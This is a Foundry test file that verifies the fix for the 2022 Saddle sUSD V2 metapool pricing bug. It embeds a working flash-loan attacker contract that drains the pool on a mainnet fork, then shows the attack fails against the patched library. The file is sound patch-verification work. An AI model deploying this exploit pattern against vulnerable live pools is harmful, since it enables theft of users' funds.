// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch test for the Saddle sUSD V2 metapool exploit (Apr 30 2022).
//
// The metapool 0x824dcD... runs swap() in the external library MetaSwapUtils at
// 0x88cc4a... (delegatecall). The library's _calculateSwap() priced the base LP
// token (saddleUSDV2) at 1:1 instead of scaling it by the base pool's virtual price.
// patch/build-runtime.py compiles the patched library (the fix Saddle shipped in
// saddle-contract PR #469) and writes the runtime this test etches over the library.

interface IEulerFL {
    function flashLoan(address receiver, address token, uint256 amount, bytes calldata data) external returns (bool);
}

interface ICurveSUSD {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
}

interface ISaddleMeta {
    function swap(uint8 i, uint8 j, uint256 dx, uint256 min_dy, uint256 deadline) external returns (uint256);
    function calculateSwap(uint8 i, uint8 j, uint256 dx) external view returns (uint256);
    function getTokenBalance(uint8 index) external view returns (uint256);
    function metaSwapStorage() external view returns (address baseSwap, uint256 baseVirtualPrice, uint256 baseCacheLastUpdated);
}

interface IBaseSwap {
    function getVirtualPrice() external view returns (uint256);
}

address constant S_EULER = 0x07df2ad9878F8797B4055230bbAE5C808b8259b3;
address constant S_USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant S_SUSD = 0x57Ab1ec28D129707052df4dF418D58a2D46d5f51;
address constant S_SADDLE_USD_V2 = 0x5f86558387293b6009d7896A61fcc86C17808D62;
address constant S_CURVE_POOL = 0xA5407eAE9Ba41422680e2e00537571bcC53efBfD;
address constant S_SADDLE_POOL = 0x824dcD7b044D60df2e89B1bB888e66D8BCf41491;
address constant S_META_SWAP_UTILS = 0x88Cc4aA0dd6Cf126b00C012dDa9f6F4fd9388b17;

// The PoC's inline attack (test/Saddle_exp.sol), moved into its own contract so it can
// run against both the original and the patched library.
contract SaddleAttacker {
    uint256 public susdIn; // sUSD put into the metapool (leg 2)
    uint256 public susdOut; // sUSD taken out of the metapool (leg 3)

    function run() external {
        IEulerFL(S_EULER).flashLoan(address(this), S_USDC, 15_000_000e6, new bytes(0));
    }

    function onFlashLoan(address, address, uint256 amount, uint256 fee, bytes calldata) external returns (bytes32) {
        attack();
        IERC20(S_USDC).approve(msg.sender, amount + fee);
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    // also callable directly with pre-funded S_USDC (no flash loan)
    function attack() public {
        uint256 amount = IERC20(S_USDC).balanceOf(address(this));
        IERC20(S_USDC).approve(S_CURVE_POOL, amount);
        ICurveSUSD(S_CURVE_POOL).exchange(1, 3, amount, 1);

        susdIn = IERC20(S_SUSD).balanceOf(address(this));
        IERC20(S_SUSD).approve(S_SADDLE_POOL, susdIn);
        ISaddleMeta(S_SADDLE_POOL).swap(0, 1, susdIn, 1, block.timestamp);

        uint256 lp = IERC20(S_SADDLE_USD_V2).balanceOf(address(this));
        IERC20(S_SADDLE_USD_V2).approve(S_SADDLE_POOL, lp);
        ISaddleMeta(S_SADDLE_POOL).swap(1, 0, lp, 1, block.timestamp);
        susdOut = IERC20(S_SUSD).balanceOf(address(this));

        IERC20(S_SUSD).approve(S_CURVE_POOL, susdOut);
        ICurveSUSD(S_CURVE_POOL).exchange(3, 1, susdOut, 1);
    }
}

contract SaddlePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x88cc4aa0dd6cf126b00c012dda9f6f4fd9388b17.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 14_684_306);
    }

    function _applyPatch() internal {
        vm.etch(S_META_SWAP_UTILS, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _poolBalances() internal view returns (uint256 susd, uint256 lp) {
        susd = IERC20(S_SUSD).balanceOf(S_SADDLE_POOL);
        lp = IERC20(S_SADDLE_USD_V2).balanceOf(S_SADDLE_POOL);
    }

    // Control: the original library pays out more sUSD than it took in and the attack nets S_USDC.
    function test_vulnerable_roundTripDrainsPool() public {
        (uint256 poolSusd0, uint256 poolLp0) = _poolBalances();
        SaddleAttacker a = new SaddleAttacker();
        a.run();
        uint256 profit = IERC20(S_USDC).balanceOf(address(a));
        (uint256 poolSusd1, uint256 poolLp1) = _poolBalances();
        emit log_named_decimal_uint("sUSD into metapool", a.susdIn(), 18);
        emit log_named_decimal_uint("sUSD out of metapool", a.susdOut(), 18);
        emit log_named_decimal_uint("attacker USDC profit", profit, 6);
        emit log_named_decimal_uint("metapool sUSD lost", poolSusd0 - poolSusd1, 18);
        assertGt(a.susdOut(), a.susdIn(), "round trip returns more sUSD");
        assertEq(profit, 2_048_923_767_697);
        assertLt(poolSusd1, poolSusd0);
        assertEq(poolLp1, poolLp0);
    }

    // Same attack, same block, patched library: the round trip loses sUSD, so the
    // flash loan cannot be repaid and the whole transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 poolSusd0, uint256 poolLp0) = _poolBalances();
        SaddleAttacker a = new SaddleAttacker();
        vm.expectRevert();
        a.run();
        (uint256 poolSusd1, uint256 poolLp1) = _poolBalances();
        assertEq(IERC20(S_USDC).balanceOf(address(a)), 0, "no USDC profit");
        assertEq(poolSusd1, poolSusd0, "metapool keeps its sUSD");
        assertEq(poolLp1, poolLp0, "metapool keeps its LP");
        emit log_named_decimal_uint("metapool sUSD (unchanged)", poolSusd1, 18);
        emit log_named_decimal_uint("metapool saddleUSDV2 (unchanged)", poolLp1, 18);
    }

    // The attack legs without the flash loan (attacker pre-funded with 15M S_USDC):
    // on the patched library the sUSD -> LP -> sUSD round trip returns less than it put in.
    function test_patched_roundTripLosesValue() public {
        _applyPatch();
        SaddleAttacker a = new SaddleAttacker();
        deal(S_USDC, address(a), 15_000_000e6);
        a.attack();
        uint256 usdcAfter = IERC20(S_USDC).balanceOf(address(a));
        emit log_named_decimal_uint("sUSD into metapool", a.susdIn(), 18);
        emit log_named_decimal_uint("sUSD out of metapool", a.susdOut(), 18);
        emit log_named_decimal_uint("USDC after round trip (from 15,000,000)", usdcAfter, 6);
        assertLt(a.susdOut(), a.susdIn(), "round trip loses sUSD");
        assertLt(usdcAfter, 15_000_000e6, "cannot repay the loan");
    }

    // An honest swap through the patched library: the quote matches the swap, the LP
    // received is priced at the base pool's virtual price, and swapping back costs fees.
    function test_patched_honestSwapsPriceLpAtVirtualPrice() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(S_USDC, user, 10_000e6);
        vm.startPrank(user);
        IERC20(S_USDC).approve(S_CURVE_POOL, 10_000e6);
        ICurveSUSD(S_CURVE_POOL).exchange(1, 3, 10_000e6, 1);
        uint256 susd = IERC20(S_SUSD).balanceOf(user);

        uint256 quote = ISaddleMeta(S_SADDLE_POOL).calculateSwap(0, 1, susd);
        IERC20(S_SUSD).approve(S_SADDLE_POOL, susd);
        uint256 lp = ISaddleMeta(S_SADDLE_POOL).swap(0, 1, susd, 1, block.timestamp);
        assertEq(lp, quote, "swap matches calculateSwap");
        assertEq(IERC20(S_SADDLE_USD_V2).balanceOf(user), lp);

        (, uint256 vp,) = ISaddleMeta(S_SADDLE_POOL).metaSwapStorage();
        uint256 lpValue = lp * vp / 1e18;
        emit log_named_decimal_uint("sUSD in", susd, 18);
        emit log_named_decimal_uint("saddleUSDV2 out", lp, 18);
        emit log_named_decimal_uint("base virtual price", vp, 18);
        emit log_named_decimal_uint("LP value at virtual price", lpValue, 18);
        assertGt(vp, 1e18);
        assertLt(lp, susd, "LP count is below the sUSD paid (LP is worth > 1 USD)");
        assertApproxEqRel(lpValue, susd, 0.01e18, "LP value ~ sUSD paid");

        IERC20(S_SADDLE_USD_V2).approve(S_SADDLE_POOL, lp);
        uint256 back = ISaddleMeta(S_SADDLE_POOL).swap(1, 0, lp, 1, block.timestamp);
        vm.stopPrank();
        emit log_named_decimal_uint("sUSD back", back, 18);
        assertLt(back, susd, "round trip costs fees, no surplus");
        assertApproxEqRel(back, susd, 0.01e18);
    }
}
